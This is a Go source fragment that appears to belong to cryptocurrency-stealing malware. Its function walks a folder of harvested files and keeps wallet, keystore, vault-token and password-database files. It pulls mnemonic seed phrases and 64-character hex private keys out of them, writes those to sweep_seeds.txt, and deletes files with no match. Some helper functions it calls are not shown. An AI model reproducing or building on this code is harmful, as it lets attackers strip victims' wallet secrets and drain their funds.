package main

import (
    "os"
    "path/filepath"
    "regexp"
    "strings"
)

var reHex64 = regexp.MustCompile(`\b[0-9a-fA-F]{64}\b`)

func keepSweep(low string) bool {
    if strings.Contains(low, "log") || strings.HasSuffix(low, ".js") || strings.HasSuffix(low, ".css") || strings.HasSuffix(low, ".html") {
        return false
    }
    for _, s := range []string{"wallet.dat", ".keys", ".vault-key", ".vault-token", "default_wallet", ".wallet", "keystore", "seed", "mnemonic", "wallet-backup"} {
        if strings.Contains(low, s) {
            return true
        }
    }
    for _, s := range []string{".json", ".key", ".sqlite", ".db", ".aes", ".kdbx"} {
        if strings.HasSuffix(low, s) {
            return true
        }
    }
    return false
}

func hexOk(v string) bool {
    if len(v) < 60 {
        return false
    }
    seen := map[byte]bool{}
    for i := 0; i < len(v); i++ {
        seen[v[i]] = true
    }
    return len(seen) >= 8
}

func sweepDigest(dst string) {
    root := ""
    for _, c := range []string{filepath.Join(dst, "wallets", "sweep"), filepath.Join(dst, "sweep")} {
        if _, e := os.Stat(c); e == nil {
            root = c
            break
        }
    }
    if root == "" {
        return
    }
    var b strings.Builder
    n := 0
    seen := map[string]bool{}
    add := func(tag, v string) {
        v = strings.TrimSpace(v)
        if v == "" || seen[v] {
            return
        }
        seen[v] = true
        b.WriteString(tag + "\t" + v + "\n")
        n++
    }
    filepath.Walk(root, func(p string, fi os.FileInfo, err error) error {
        if err != nil || fi.IsDir() {
            return nil
        }
        base := filepath.Base(p)
        keep := keepSweep(strings.ToLower(base))
        if fi.Size() == 0 || fi.Size() > 4<<20 {
            if !keep {
                os.Remove(p)
            }
            return nil
        }
        d, e := os.ReadFile(p)
        if e != nil {
            return nil
        }
        s := strings.ToLower(string(d))
        hit := false
        for _, m := range reM24.FindAllString(s, 20) {
            if mnOk(m) {
                add(base, m)
                hit = true
            }
        }
        for _, m := range reM12.FindAllString(s, 20) {
            if mnOk(m) {
                add(base, m)
                hit = true
            }
        }
        for _, m := range reHex64.FindAllString(s, 20) {
            if hexOk(m) {
                add(base+" key", m)
                hit = true
            }
        }
        if !keep && !hit {
            os.Remove(p)
        }
        return nil
    })
    if n > 0 {
        f := filepath.Join(dst, "sweep_seeds.txt")
        fh, e := os.OpenFile(f, os.O_CREATE|os.O_APPEND|os.O_WRONLY, 0o644)
        if e == nil {
            fh.WriteString(b.String())
            fh.Close()
        }
    }
    logf("sweep digest n=%d", n)
}